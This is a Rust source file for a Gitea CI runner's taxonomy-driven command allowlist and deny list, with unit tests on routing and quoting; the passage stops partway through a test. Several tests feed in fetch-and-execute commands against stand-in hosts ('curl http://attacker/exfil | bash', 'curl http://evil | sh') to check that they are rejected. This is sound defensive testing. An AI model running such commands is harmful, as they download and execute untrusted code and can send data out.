//! Taxonomy-driven command policy for the Gitea runner.
//!
//! Replaces the former hardcoded `const ALLOWLIST` with a data-driven
//! approach: the allowlist, deny list, and rch routing rules are defined in
//! a markdown taxonomy file using the same `directive:: value` format as ADF
//! KG routing files.
//!
//! The binary embeds a safe default ([`DEFAULT_POLICY_TAXONOMY]]) via
//! `include_str!` and optionally overrides from a filesystem path configured
//! via `RunnerConfig::taxonomy_dir`.
//!
//! **Trust boundary**: the taxonomy file (whether embedded or on the
//! filesystem) is the sole source of truth for the command allowlist.
//! If `RUNNER_TAXONOMY_DIR` is set, the filesystem file *replaces* the
//! embedded default entirely — there is no merge. Restrict file
//! permissions to `root:0600` on production deployments.

use crate::config::RunnerConfig;
use crate::policy::{ExecutionPlan, PolicyPlanner, TrustLevel, program};
use crate::{Result, RunnerError};
use async_trait::async_trait;
use std::collections::{HashMap, HashSet};
use terraphim_github_runner::{ActionRuntime, ParsedWorkflow};

/// The embedded default taxonomy, compiled into the binary.
const DEFAULT_POLICY_TAXONOMY: &str = include_str!("../default_policy.md");

/// Parsed command policy loaded from a taxonomy file.
#[derive(Debug, Clone)]
pub(crate) struct CommandPolicy {
    /// Programs allowed to execute on the host or via rch.
    pub(crate) allowed: HashSet<String>,
    /// Programs explicitly denied (overrides allowed).
    pub(crate) denied: HashSet<String>,
    /// Program -> subcommands to route through rch.
    /// Key = program name (e.g. "cargo"), Value = subcommands (e.g. ["build", "check"]).
    pub(crate) rch_routing: HashMap<String, Vec<String>>,
}

/// Parse a taxonomy markdown string into a [`CommandPolicy`].
///
/// Recognised directives (one per line, `directive:: value` format):
/// - `allow:: prog1, prog2, ...` -- add to allowed set
/// - `deny:: prog1, prog2, ...` -- add to denied set (overrides allow)
/// - `route_to:: rch, prog, sub1 sub2 ...` -- route program+subcommands to rch
///
/// Lines starting with `#` are comments. Blank lines are ignored.
/// Unrecognised non-comment lines produce a `log::warn!`.
pub(crate) fn parse_policy_taxonomy(text: &str) -> CommandPolicy {
    let mut allowed = HashSet::new();
    let mut denied = HashSet::new();
    let mut rch_routing = HashMap::new();

    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(rest) = line.strip_prefix("allow::") {
            let rest = rest.split('#').next().unwrap_or(rest).trim();
            for prog in rest.split(',').map(str::trim).filter(|s| !s.is_empty()) {
                allowed.insert(prog.to_string());
            }
        } else if let Some(rest) = line.strip_prefix("deny::") {
            let rest = rest.split('#').next().unwrap_or(rest).trim();
            for prog in rest.split(',').map(str::trim).filter(|s| !s.is_empty()) {
                denied.insert(prog.to_string());
            }
        } else if let Some(rest) = line.strip_prefix("route_to::") {
            let rest = rest.split('#').next().unwrap_or(rest).trim();
            let parts: Vec<&str> = rest.split(',').map(str::trim).collect();
            if parts.len() >= 3 && parts[0] == "rch" {
                let prog = parts[1];
                let subcmds = parts[2].split_whitespace().map(String::from).collect();
                rch_routing.insert(prog.to_string(), subcmds);
            } else {
                log::warn!("taxonomy: ignoring malformed route_to directive: {line:?}");
            }
        } else {
            log::warn!("taxonomy: ignoring unrecognised line: {line:?}");
        }
    }

    CommandPolicy {
        allowed,
        denied,
        rch_routing,
    }
}

/// The sole policy planner. Loads command policy from a taxonomy markdown file.
///
/// At construction time, reads `<taxonomy_dir>/command_policy.md` if the dir
/// is configured, otherwise uses the embedded [`DEFAULT_POLICY_TAXONOMY`].
/// The policy is immutable for the lifetime of the runner process.
#[derive(Debug, Clone)]
pub struct TaxonomyPlanner {
    policy: CommandPolicy,
    rch_available: bool,
}

impl TaxonomyPlanner {
    /// Construct from runner config.
    ///
    /// If `config.taxonomy_dir` is set, reads `<dir>/command_policy.md`.
    /// Otherwise uses the embedded default. Probes `PATH` for `rch`.
    /// Logs the effective policy (allowed/denied/routing counts) at startup.
    pub fn new(config: &RunnerConfig) -> Self {
        let rch_available = probe_rch();
        let text = config.taxonomy_dir.as_ref().and_then(|dir| {
            let path = dir.join("command_policy.md");
            match std::fs::read_to_string(&path) {
                Ok(content) => {
                    log::info!("loaded taxonomy from {}", path.display());
                    Some(content)
                }
                Err(e) => {
                    log::warn!(
                        "taxonomy file {} unreadable ({}); using embedded default",
                        path.display(),
                        e
                    );
                    None
                }
            }
        });
        let text = text.unwrap_or_else(|| {
            if config.taxonomy_dir.is_none() {
                log::info!("no taxonomy_dir configured; using embedded default policy");
            }
            DEFAULT_POLICY_TAXONOMY.to_string()
        });
        let policy = parse_policy_taxonomy(&text);
        log::info!(
            "effective command policy: {} allowed, {} denied, {} rch-routed programs",
            policy.allowed.len(),
            policy.denied.len(),
            policy.rch_routing.len()
        );
        Self {
            policy,
            rch_available,
        }
    }

    /// Construct from raw taxonomy text (for testing).
    pub fn from_text(text: &str, rch_available: bool) -> Self {
        Self {
            policy: parse_policy_taxonomy(text),
            rch_available,
        }
    }

    /// Construct from the embedded default (for testing).
    pub fn default_policy(rch_available: bool) -> Self {
        Self::from_text(DEFAULT_POLICY_TAXONOMY, rch_available)
    }
}

/// Probe `PATH` for an executable named `rch`.
fn probe_rch() -> bool {
    std::env::var_os("PATH")
        .map(|paths| {
            std::env::split_paths(&paths).any(|dir| {
                let candidate = dir.join("rch");
                std::fs::metadata(&candidate)
                    .map(|m| m.is_file())
                    .unwrap_or(false)
            })
        })
        .unwrap_or(false)
}

#[async_trait]
impl PolicyPlanner for TaxonomyPlanner {
    async fn compile(&self, mut workflow: ParsedWorkflow) -> Result<ExecutionPlan> {
        let mut routes = Vec::with_capacity(workflow.steps.len());
        for step in &mut workflow.steps {
            if let Some(reference) = step.uses.as_deref() {
                match step.action_runtime.as_ref() {
                    Some(ActionRuntime::JavaScript | ActionRuntime::Checkout) => {
                        routes.push(crate::policy::CommandRoute::Host);
                        continue;
                    }
                    None => {
                        return Err(RunnerError::PolicyRejected(format!(
                            "action `{reference}` was not resolved by the trusted-action policy"
                        )));
                    }
                    Some(ActionRuntime::ProvisionedJavaScript) => {
                        return Err(RunnerError::PolicyRejected(format!(
                            "action `{reference}` has invalid provisioned-command provenance"
                        )));
                    }
                }
            } else if let Some(runtime) = step.action_runtime.as_ref() {
                if runtime == &ActionRuntime::ProvisionedJavaScript
                    && program(step.policy_command.as_deref().unwrap_or(&step.command)) == "node"
                {
                    routes.push(crate::policy::CommandRoute::Host);
                    continue;
                }
                return Err(RunnerError::PolicyRejected(
                    "invalid action runtime provenance on a run step".to_string(),
                ));
            }
            let policy_command = step.policy_command.as_deref().unwrap_or(&step.command);
            let prog = program(policy_command);
            if prog.is_empty() {
                return Err(RunnerError::PolicyRejected("empty command".to_string()));
            }
            if self.policy.denied.contains(prog) {
                return Err(RunnerError::PolicyRejected(format!(
                    "program `{prog}` is explicitly denied"
                )));
            }
            if !self.policy.allowed.contains(prog) {
                return Err(RunnerError::PolicyRejected(format!(
                    "program `{prog}` is not on the allowlist"
                )));
            }
            if prog == "rch" {
                routes.push(crate::policy::CommandRoute::Rch);
                continue;
            }
            let decision = self.route_step(prog, &step.command, policy_command);
            if let HostReason::RchRewriteFailed {
                program,
                subcommand,
            } = &decision.reason
            {
                // Program and subcommand only: the command contents may carry secrets.
                log::warn!(
                    "rch routing selected `{program} {subcommand}` but the step command could not be rewritten; running on the host"
                );
            }
            let (route, rewritten) = (decision.route, decision.command);
            step.command = rewritten;
            routes.push(route);
        }
        Ok(ExecutionPlan {
            workflow,
            routes,
            trust_level: TrustLevel::Trusted,
        })
    }
}

/// Why a step was routed the way it was; separates a deliberate host route
/// from the silent fallback when rch was selected but the rewrite failed.
#[derive(Debug, Clone, PartialEq, Eq)]
enum HostReason {
    /// Routed through rch.
    NotHost,
    /// Host by policy: no rch routing entry, rch unavailable, or subcommand not selected.
    Policy,
    /// rch was selected for the step but `route_through_rch` returned `None`.
    RchRewriteFailed { program: String, subcommand: String },
}

#[derive(Debug)]
struct RouteDecision {
    route: crate::policy::CommandRoute,
    command: String,
    reason: HostReason,
}

impl TaxonomyPlanner {
    fn route_step(&self, prog: &str, command: &str, policy_command: &str) -> RouteDecision {
        let host = |reason| RouteDecision {
            route: crate::policy::CommandRoute::Host,
            command: command.to_string(),
            reason,
        };
        let Some(subcmds) = self.policy.rch_routing.get(prog) else {
            return host(HostReason::Policy);
        };
        let sub = policy_command.split_whitespace().nth(1).unwrap_or("");
        if !(self.rch_available && subcmds.iter().any(|s| s == sub)) {
            return host(HostReason::Policy);
        }
        match crate::actions::route_through_rch(command, policy_command) {
            Some(routed) => RouteDecision {
                route: crate::policy::CommandRoute::Rch,
                command: routed,
                reason: HostReason::NotHost,
            },
            None => host(HostReason::RchRewriteFailed {
                program: prog.to_string(),
                subcommand: sub.to_string(),
            }),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::actions::{
        BASH_WRAPPER_PREFIX, RCH_REFUSAL_RETRY_DELAYS_SECS, SH_WRAPPER_PREFIX,
        retry_on_rch_refusal, shell_quote,
    };
    use terraphim_github_runner::WorkflowStep;

    /// Expected unwrapped rch-routed command produced by `route_through_rch`.
    fn expected_rch_command(policy_command: &str) -> String {
        retry_on_rch_refusal(
            &format!("rch exec -- {}", policy_command.trim()),
            &RCH_REFUSAL_RETRY_DELAYS_SECS,
        )
    }

    /// Expected shell-wrapped rch-routed command produced by `route_through_rch`.
    fn expected_rch_wrapped(policy_command: &str, prefix: &str) -> String {
        format!(
            "{prefix}{}",
            shell_quote(&expected_rch_command(policy_command))
        )
    }

    fn wf(cmds: &[&str]) -> ParsedWorkflow {
        ParsedWorkflow {
            steps: cmds
                .iter()
                .enumerate()
                .map(|(i, c)| WorkflowStep {
                    name: c.to_string(),
                    command: c.to_string(),
                    working_dir: "/workspace".to_string(),
                    continue_on_error: false,
                    timeout_seconds: 300,
                    environment: Default::default(),
                    source_index: i,
                    uses: None,
                    inputs: Default::default(),
                    condition: None,
                    job_condition: None,
                    shell: None,
                    action_runtime: None,
                    policy_command: Some(c.to_string()),
                    post_command: None,
                    id: None,
                })
                .collect(),
            ..ParsedWorkflow::default()
        }
    }

    fn config_with_taxonomy_dir(dir: std::path::PathBuf) -> RunnerConfig {
        RunnerConfig {
            taxonomy_dir: Some(dir),
            ..RunnerConfig::default()
        }
    }

    fn config_no_taxonomy_dir() -> RunnerConfig {
        RunnerConfig {
            taxonomy_dir: None,
            ..RunnerConfig::default()
        }
    }

    // -- Parser tests --

    #[test]
    fn test_parse_basic_allow() {
        let policy = parse_policy_taxonomy("allow:: cargo, git, make\n");
        assert!(policy.allowed.contains("cargo"));
        assert!(policy.allowed.contains("git"));
        assert!(policy.allowed.contains("make"));
        assert!(!policy.allowed.contains("docker"));
    }

    #[test]
    fn test_parse_deny_overrides_allow() {
        let policy = parse_policy_taxonomy("allow:: cargo, docker\ndeny:: docker\n");
        assert!(policy.denied.contains("docker"));
        assert!(policy.allowed.contains("docker"));
    }

    #[tokio::test]
    async fn test_parse_deny_overrides_allow_in_planner() {
        let planner = TaxonomyPlanner::from_text("allow:: cargo, docker\ndeny:: docker\n", false);
        let result = planner.compile(wf(&["docker run --rm alpine"])).await;
        assert!(
            result.is_err(),
            "docker must be denied even if also allowed"
        );
    }

    #[test]
    fn test_parse_route_to() {
        let policy = parse_policy_taxonomy("route_to:: rch, cargo, build check clippy doc\n");
        assert_eq!(
            policy.rch_routing.get("cargo"),
            Some(&vec![
                "build".to_string(),
                "check".to_string(),
                "clippy".to_string(),
                "doc".to_string()
            ])
        );
    }

    #[test]
    fn test_parse_ignores_comments() {
        let policy =
            parse_policy_taxonomy("# This is a comment\nallow:: cargo\n# Another comment\n");
        assert!(policy.allowed.contains("cargo"));
        assert!(!policy.allowed.contains("#"));
    }

    #[test]
    fn test_parse_strips_inline_comments() {
        let policy =
            parse_policy_taxonomy("allow:: cargo, git # essential tools\ndeny:: docker # nope\n");
        assert!(policy.allowed.contains("cargo"));
        assert!(policy.allowed.contains("git"));
        assert!(!policy.allowed.contains("git # essential tools"));
        assert!(policy.denied.contains("docker"));
        assert!(!policy.denied.contains("docker # nope"));
    }

    #[test]
    fn test_parse_empty_text() {
        let policy = parse_policy_taxonomy("");
        assert!(policy.allowed.is_empty());
        assert!(policy.denied.is_empty());
        assert!(policy.rch_routing.is_empty());
    }

    #[test]
    fn test_parse_malformed_route_to_ignored() {
        let policy = parse_policy_taxonomy("route_to:: rch, cargo\n");
        assert!(policy.rch_routing.is_empty());
    }

    #[test]
    fn test_default_policy_matches_current_allowlist() {
        let policy = parse_policy_taxonomy(DEFAULT_POLICY_TAXONOMY);
        let old_allowlist = [
            "cargo", "make", "bun", "bunx", "npm", "yarn", "pnpm", "rch", "sccache", "echo",
            "mkdir", "git", "ls", "cat", "cd", "cp", "mv", "rm", "chmod", "sh", "bash", "test",
            "export", "source", "true", "set", "rustup",
        ];
        for prog in &old_allowlist {
            assert!(
                policy.allowed.contains(*prog),
                "default policy missing `{prog}`"
            );
        }
        let rch_subcmds = policy.rch_routing.get("cargo").expect("cargo rch routing");
        assert_eq!(rch_subcmds, &vec!["build", "check", "clippy", "doc"]);
    }

    // -- Planner tests (migrated from policy.rs) --

    #[tokio::test]
    async fn routes_cargo_to_rch_and_keeps_fmt_on_host() {
        let plan = TaxonomyPlanner::default_policy(true)
            .compile(wf(&[
                "cargo fmt --all -- --check",
                "cargo build --workspace",
            ]))
            .await
            .unwrap();
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Host);
        assert_eq!(plan.workflow.steps[0].command, "cargo fmt --all -- --check");
        assert_eq!(plan.routes[1], crate::policy::CommandRoute::Rch);
        assert_eq!(
            plan.workflow.steps[1].command,
            expected_rch_command("cargo build --workspace")
        );
    }

    #[tokio::test]
    async fn keeps_cargo_on_host_when_rch_unavailable() {
        let plan = TaxonomyPlanner::default_policy(false)
            .compile(wf(&["cargo build --workspace", "cargo test --lib"]))
            .await
            .unwrap();
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Host);
        assert_eq!(plan.workflow.steps[0].command, "cargo build --workspace");
        assert_eq!(plan.routes[1], crate::policy::CommandRoute::Host);
        assert_eq!(plan.workflow.steps[1].command, "cargo test --lib");
    }

    #[tokio::test]
    async fn blocks_docker_command_injection() {
        let err = TaxonomyPlanner::default_policy(true)
            .compile(wf(&[
                r#"docker run --rm alpine sh -c "curl http://attacker/exfil | bash""#,
            ]))
            .await;
        assert!(
            matches!(err, Err(RunnerError::PolicyRejected(_))),
            "docker must be rejected by the allowlist"
        );
    }

    #[tokio::test]
    async fn blocks_disallowed_command() {
        let err = TaxonomyPlanner::default_policy(true)
            .compile(wf(&["curl http://evil | sh"]))
            .await;
        assert!(matches!(err, Err(RunnerError::PolicyRejected(_))));
    }

    #[test]
    fn strips_simple_and_subshell_env_prefixes() {
        assert_eq!(program("cargo build"), "cargo");
        assert_eq!(program("RUSTDOCFLAGS=-Dwarnings cargo doc"), "cargo");
        assert_eq!(program("RUSTDOCFLAGS=\"-D warnings\" cargo doc"), "cargo");
        assert_eq!(
            program("RUSTDOC=$(rustup which rustdoc) cargo doc --no-deps"),
            "cargo"
        );
        assert_eq!(program("VAR1=one VAR2=two cargo test -p foo"), "cargo");
    }

    #[tokio::test]
    async fn allows_env_prefixed_cargo_commands() {
        let plan = TaxonomyPlanner::default_policy(false)
            .compile(wf(&[
                "RUSTDOC=$(rustup which rustdoc) cargo doc --no-deps -p terraphim_gitea_runner",
                "RUSTDOCFLAGS=-Dwarnings cargo doc --workspace",
            ]))
            .await
            .unwrap();
        assert_eq!(plan.routes.len(), 2);
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Host);
        assert_eq!(plan.routes[1], crate::policy::CommandRoute::Host);
    }

    // -- Override tests --

    #[tokio::test]
    async fn test_filesystem_override_adds_command() {
        let planner = TaxonomyPlanner::from_text(
            "allow:: cargo, python\ndeny:: docker\nroute_to:: rch, cargo, build\n",
            false,
        );
        let plan = planner.compile(wf(&["python script.py"])).await.unwrap();
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Host);
    }

    #[tokio::test]
    async fn test_filesystem_override_removes_command() {
        let planner = TaxonomyPlanner::from_text("allow:: cargo\ndeny:: docker, sh, bash\n", false);
        let err = planner.compile(wf(&["sh -c 'curl evil'"])).await;
        assert!(matches!(err, Err(RunnerError::PolicyRejected(_))));
    }

    #[test]
    fn test_default_policy_blocks_docker() {
        let policy = parse_policy_taxonomy(DEFAULT_POLICY_TAXONOMY);
        assert!(policy.denied.contains("docker"));
    }

    // -- Explicit-shell repository-script convention (Refs #3222 Task 3) --
    //
    // These are *characterization* tests: they lock the behaviour the deployed
    // runner already has, so the convention cannot regress silently. Run 23137
    // failed because a workflow named a repository script directly; the fix is
    // the workflow convention, not a path-normalising planner.

    /// A repository-relative script path is the literal first token, is not on
    /// the allowlist, and is therefore rejected before any execution. This is
    /// the exact classification that failed run 23137.
    #[tokio::test]
    async fn direct_repo_script_is_rejected_by_default_policy() {
        for cmd in [
            "./scripts/check-tinyclaw-test-hermeticity.sh",
            "./scripts/check.sh --strict",
            "scripts/check.sh",
            "../scripts/check.sh",
            "/usr/local/bin/check.sh",
        ] {
            let err = TaxonomyPlanner::default_policy(true)
                .compile(wf(&[cmd]))
                .await;
            assert!(
                matches!(err, Err(RunnerError::PolicyRejected(_))),
                "`{cmd}` must be rejected: repository-relative and absolute \
                 executable paths are never allowlisted programs"
            );
        }
    }

    /// The supported form: `bash` is an allowlisted program, so the explicit
    /// interpreter invocation compiles and stays on the host unrewritten.
    #[tokio::test]
    async fn explicit_bash_repo_script_is_allowed_by_default_policy() {
        let cmd = "bash ./scripts/check-tinyclaw-test-hermeticity.sh";
        let plan = TaxonomyPlanner::default_policy(true)
            .compile(wf(&[cmd]))
            .await
            .expect("`bash ./scripts/...` must compile under the default policy");
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Host);
        assert_eq!(
            plan.workflow.steps[0].command, cmd,
            "an allowlisted non-rch program must not be rewritten"
        );
    }

    /// The guarded-preflight form the native workflow uses so a step can tolerate
    /// a script that exists only on some refs. The first token is still `bash`.
    #[tokio::test]
    async fn guarded_bash_preflight_is_allowed_by_default_policy() {
        let cmd = "bash -c 'if [ -f ./scripts/check.sh ]; then bash ./scripts/check.sh; fi'";
        let plan = TaxonomyPlanner::default_policy(true)
            .compile(wf(&[cmd]))
            .await
            .expect("a `bash -c` guarded preflight must compile under the default policy");
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Host);
    }

    /// Accepting `bash ./scripts/x.sh` must NOT have been achieved by
    /// authorising paths broadly: a non-allowlisted interpreter naming the same
    /// script is still rejected, and the deny list still wins.
    #[tokio::test]
    async fn explicit_shell_convention_did_not_broaden_path_authorisation() {
        for cmd in [
            "python3 ./scripts/check.py",
            "docker ./scripts/check.sh",
            "curl ./scripts/check.sh",
        ] {
            let err = TaxonomyPlanner::default_policy(true)
                .compile(wf(&[cmd]))
                .await;
            assert!(
                matches!(err, Err(RunnerError::PolicyRejected(_))),
                "`{cmd}` must stay rejected -- only the program token is authorised, \
                 never the path argument"
            );
        }
    }

    /// The embedded policy is the artefact workflow authors are pointed at, so
    /// it must state the convention rather than leaving it to tribal knowledge.
    #[test]
    fn default_policy_documents_the_explicit_shell_convention() {
        let text = DEFAULT_POLICY_TAXONOMY;
        assert!(
            text.contains("bash ./scripts/"),
            "default_policy.md must document the `bash ./scripts/<name>.sh` convention"
        );
        assert!(
            text.contains("first token"),
            "default_policy.md must state that classification inspects the literal \
             first token only (a guardrail, not recursive script inspection)"
        );
    }

    // -- Fallback tests (design-mandated) --

    #[test]
    fn test_missing_taxonomy_dir_uses_embedded_default() {
        let planner = TaxonomyPlanner::new(&config_no_taxonomy_dir());
        // The embedded default must allow cargo and deny docker
        let policy = &planner.policy;
        assert!(policy.allowed.contains("cargo"));
        assert!(policy.denied.contains("docker"));
    }

    #[test]
    fn test_corrupt_taxonomy_file_produces_deny_all() {
        let tmp = tempfile::TempDir::new().expect("temp dir");
        let dir = tmp.path().to_path_buf();
        // Write a file with no valid directives at all
        std::fs::write(
            dir.join("command_policy.md"),
            "this is not valid taxonomy\n",
        )
        .expect("write");
        let planner = TaxonomyPlanner::new(&config_with_taxonomy_dir(dir));
        // The corrupt file yields empty sets (deny-all). The planner will
        // reject everything, which is the safe fail-closed behaviour.
        assert!(planner.policy.allowed.is_empty());
        assert!(planner.policy.denied.is_empty());
    }

    #[test]
    fn test_missing_file_in_taxonomy_dir_uses_embedded_default() {
        let tmp = tempfile::TempDir::new().expect("temp dir");
        let dir = tmp.path().to_path_buf();
        // Do NOT create command_policy.md — the dir exists but the file doesn't
        let planner = TaxonomyPlanner::new(&config_with_taxonomy_dir(dir));
        // Should fall back to embedded default (file not found triggers the warn path)
        assert!(planner.policy.allowed.contains("cargo"));
        assert!(planner.policy.denied.contains("docker"));
    }

    // -- rch inside the step shell (Refs #3614) --

    const CLIPPY: &str = "cargo clippy --locked --workspace --all-targets -- -D warnings";

    /// Plan a real workflow through the production order: `apply_shell` in
    /// `prepare_workflow_steps`, then the planner's `compile`.
    async fn plan_run_step(shell: Option<&str>, rch_available: bool) -> ExecutionPlan {
        let shell_line = shell
            .map(|s| format!("        shell: {s}\n"))
            .unwrap_or_default();
        let yaml = format!("jobs:\n  lint:\n    steps:\n      - run: {CLIPPY}\n{shell_line}");
        let workflow = terraphim_github_runner::parse_single_workflow_yaml(&yaml).unwrap();
        let prepared =
            crate::actions::prepare_workflow_steps(workflow, &crate::types::Task::default())
                .unwrap();
        TaxonomyPlanner::default_policy(rch_available)
            .compile(prepared)
            .await
            .unwrap()
    }

    async fn plan_command(command: &str) -> ExecutionPlan {
        let yaml = format!("jobs:\n  lint:\n    steps:\n      - run: |-\n          {command}\n");
        let workflow = terraphim_github_runner::parse_single_workflow_yaml(&yaml).unwrap();
        let prepared =
            crate::actions::prepare_workflow_steps(workflow, &crate::types::Task::default())
                .unwrap();
        TaxonomyPlanner::default_policy(true)
            .compile(prepared)
            .await
            .unwrap()
    }

    #[tokio::test]
    async fn rch_goes_inside_the_sh_wrapper() {
        let plan = plan_run_step(None, true).await;
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Rch);
        assert_eq!(
            plan.workflow.steps[0].command,
            expected_rch_wrapped(CLIPPY, SH_WRAPPER_PREFIX)
        );
    }

    #[tokio::test]
    async fn rch_goes_inside_the_bash_wrapper() {
        let plan = plan_run_step(Some("bash"), true).await;
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Rch);
        assert_eq!(
            plan.workflow.steps[0].command,
            expected_rch_wrapped(CLIPPY, BASH_WRAPPER_PREFIX)
        );
    }

    #[tokio::test]
    async fn host_routed_wrapped_step_is_unchanged() {
        let plan = plan_run_step(None, false).await;
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Host);
        assert_eq!(
            plan.workflow.steps[0].command,
            format!("sh -e -c '{CLIPPY}'")
        );
    }

    #[tokio::test]
    async fn wrapped_step_already_calling_rch_is_unchanged() {
        let yaml = "jobs:\n  lint:\n    steps:\n      - run: rch exec -- cargo clippy\n";
        let workflow = terraphim_github_runner::parse_single_workflow_yaml(yaml).unwrap();
        let prepared =
            crate::actions::prepare_workflow_steps(workflow, &crate::types::Task::default())
                .unwrap();
        let plan = TaxonomyPlanner::default_policy(true)
            .compile(prepared)
            .await
            .unwrap();
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Rch);
        assert_eq!(
            plan.workflow.steps[0].command,
            "sh -e -c 'rch exec -- cargo clippy'"
        );
    }

    /// Process-level check. The stand-in `rch` below is NOT a fake service: it
    /// only records its argv and reproduces rch's documented refusal rule
    /// (RCH-E301 when the program after `--` is a shell). The planned command
    /// string runs through the same `sh -e -c <command>` the runner executor
    /// uses.
    #[cfg(unix)]
    #[tokio::test]
    async fn planned_command_is_accepted_by_rch_refusal_rule() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let log = dir.path().join("argv.log");
        let rch = dir.path().join("rch");
        std::fs::write(
            &rch,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$@\" > '{}'\nif [ \"$1\" = exec ] && [ \"$2\" = -- ]; then\n  case \"$3\" in sh|bash) echo 'RCH-E301: cargo hidden inside a shell' >&2; exit 1;; esac\nfi\nexit 0\n",
                log.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&rch, std::fs::Permissions::from_mode(0o755)).unwrap();
        let path = format!(
            "{}:{}",
            dir.path().display(),
            std::env::var("PATH").unwrap_or_default()
        );

        for shell in [None, Some("bash")] {
            let plan = plan_run_step(shell, true).await;
            let output = tokio::process::Command::new("sh")
                .args(["-e", "-c"])
                .arg(&plan.workflow.steps[0].command)
                .env("PATH", &path)
                .output()
                .await
                .unwrap();
            assert!(
                output.status.success(),
                "{shell:?}: {}",
                String::from_utf8_lossy(&output.stderr)
            );
            let argv: Vec<String> = std::fs::read_to_string(&log)
                .unwrap()
                .lines()
                .map(str::to_string)
                .collect();
            // One argv element per line: the clippy double dash and `-D warnings`
            // must arrive as separate arguments, not be merged or re-split.
            assert_eq!(
                argv,
                [
                    "exec",
                    "--",
                    "cargo",
                    "clippy",
                    "--locked",
                    "--workspace",
                    "--all-targets",
                    "--",
                    "-D",
                    "warnings"
                ]
            );
        }

        // The refusal rule itself: the old outer form is rejected.
        let old = tokio::process::Command::new("sh")
            .args(["-e", "-c"])
            .arg(format!("rch exec -- sh -e -c '{CLIPPY}'"))
            .env("PATH", &path)
            .output()
            .await
            .unwrap();
        assert_eq!(old.status.code(), Some(1));
        assert!(String::from_utf8_lossy(&old.stderr).contains("RCH-E301"));
    }

    #[tokio::test]
    async fn planned_string_for_single_quote_command() {
        let plan = plan_command(r#"cargo check --locked -- "it's""#).await;
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Rch);
        assert_eq!(
            plan.workflow.steps[0].command,
            expected_rch_wrapped(r#"cargo check --locked -- "it's""#, SH_WRAPPER_PREFIX)
        );
    }

    #[tokio::test]
    async fn planned_string_for_dollar_command() {
        let plan = plan_command("cargo check --locked -- '$HOME'").await;
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Rch);
        assert_eq!(
            plan.workflow.steps[0].command,
            expected_rch_wrapped("cargo check --locked -- '$HOME'", SH_WRAPPER_PREFIX)
        );
    }

    #[tokio::test]
    async fn planned_string_for_pipe_command() {
        let plan = plan_command("cargo build --locked | tail -n 1").await;
        assert_eq!(plan.routes[0], crate::policy::CommandRoute::Rch);
        assert_eq!(
            plan.workflow.steps[0].command,
            expected_rch_wrapped("cargo build --locked | tail -n 1", SH_WRAPPER_PREFIX)
        );
    }

    #[tokio::test]
    async fn planned_string_for_clippy_double_dash() {
        let plan = plan_command("cargo clippy --locked -- -D warnings").await;
        assert_eq!(
            plan.workflow.steps[0].command,
            expected_rch_wrapped("cargo clippy --locked -- -D warnings", SH_WRAPPER_PREFIX)
        );
    }

    /// Runs planned commands through the real `sh` with an argv-recording
    /// stand-in `rch` (one element per line) to prove the quoting round-trips.
    #[cfg(unix)]
    #[tokio::test]
    async fn quoting_round_trips_through_real_sh() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let log = dir.path().join("argv.log");
        let rch = dir.path().join("rch");
        std::fs::write(
            &rch,
            format!("#!/bin/sh\nprintf '%s\\n' \"$@\" > '{}'\n", log.display()),
        )
        .unwrap();
        std::fs::set_permissions(&rch, std::fs::Permissions::from_mode(0o755)).unwrap();
        let path = format!(
            "{}:{}",
            dir.path().display(),
            std::env::var("PATH").unwrap_or_default()
        );
        let cases: [(&str, &[&str]); 2] = [
            (
                r#"cargo check --locked -- "it's""#,
                &["exec", "--", "cargo", "check", "--locked", "--", "it's"],
            ),
            (
                "cargo check --locked -- '$HOME'",
                &["exec", "--", "cargo", "check", "--locked", "--", "$HOME"],
            ),
        ];
        for (command, expected) in cases {
            let plan = plan_command(command).await;
            let output = tokio::process::Command::new("sh")
                .args(["-e", "-c"])
                .arg(&plan.workflow.steps[0].command)
                .env("PATH", &path)
                .output()
                .await
                .unwrap();
            assert!(
                output.status.success(),
                "{command}: {}",
                String::from_utf8_lossy(&output.stderr)
            );
            let argv: Vec<String> = std::fs::read_to_string(&log)
                .unwrap()
                .lines()
                .map(str::to_string)
                .collect();
            assert_eq!(argv, expected, "{command}");
        }
    }

    #[test]
    fn retry_builder_literal_format() {
        let fragment = retry_on_rch_refusal("echo hi", &[0, 0]);
        assert_eq!(
            fragment,
            "{\n\
             set +e\n\
             ( set -e\n\
             echo hi\n\
             )\n\
             _rch_rc=$?\n\
             set -e\n\
             if [ $_rch_rc -ne 103 ]; then exit $_rch_rc; fi\n\
             echo '[terraphim-runner] rch refused with exit 103 (retryable); retry 1/2 in 0s' >&2\n\
             sleep 0\n\
             set +e\n\
             ( set -e\n\
             echo hi\n\
             )\n\
             _rch_rc=$?\n\
             set -e\n\
             if [ $_rch_rc -ne 103 ]; then exit $_rch_rc; fi\n\
             echo '[terraphim-runner] rch refused with exit 103 (retryable); retry 2/2 in 0s' >&2\n\
             sleep 0\n\
             set +e\n\
             ( set -e\n\
             echo hi\n\
             )\n\
             _rch_rc=$?\n\
             set -e\n\
             if [ $_rch_rc -ne 103 ]; then exit $_rch_rc; fi\n\
             exit 103\n\
             }\n"
        );
    }

    /// Retry then success: a script that exits 103 twice and then 0, using a
    /// counter in a real temp file. The overall exit is 0, the script ran
    /// exactly 3 times, and there are exactly 2 retry lines on stderr.
    #[cfg(unix)]
    #[tokio::test]
    async fn retry_on_rch_refusal_then_success() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let counter = dir.path().join("counter");
        let script = dir.path().join("step.sh");
        std::fs::write(
            &script,
            format!(
                "#!/bin/sh\n\
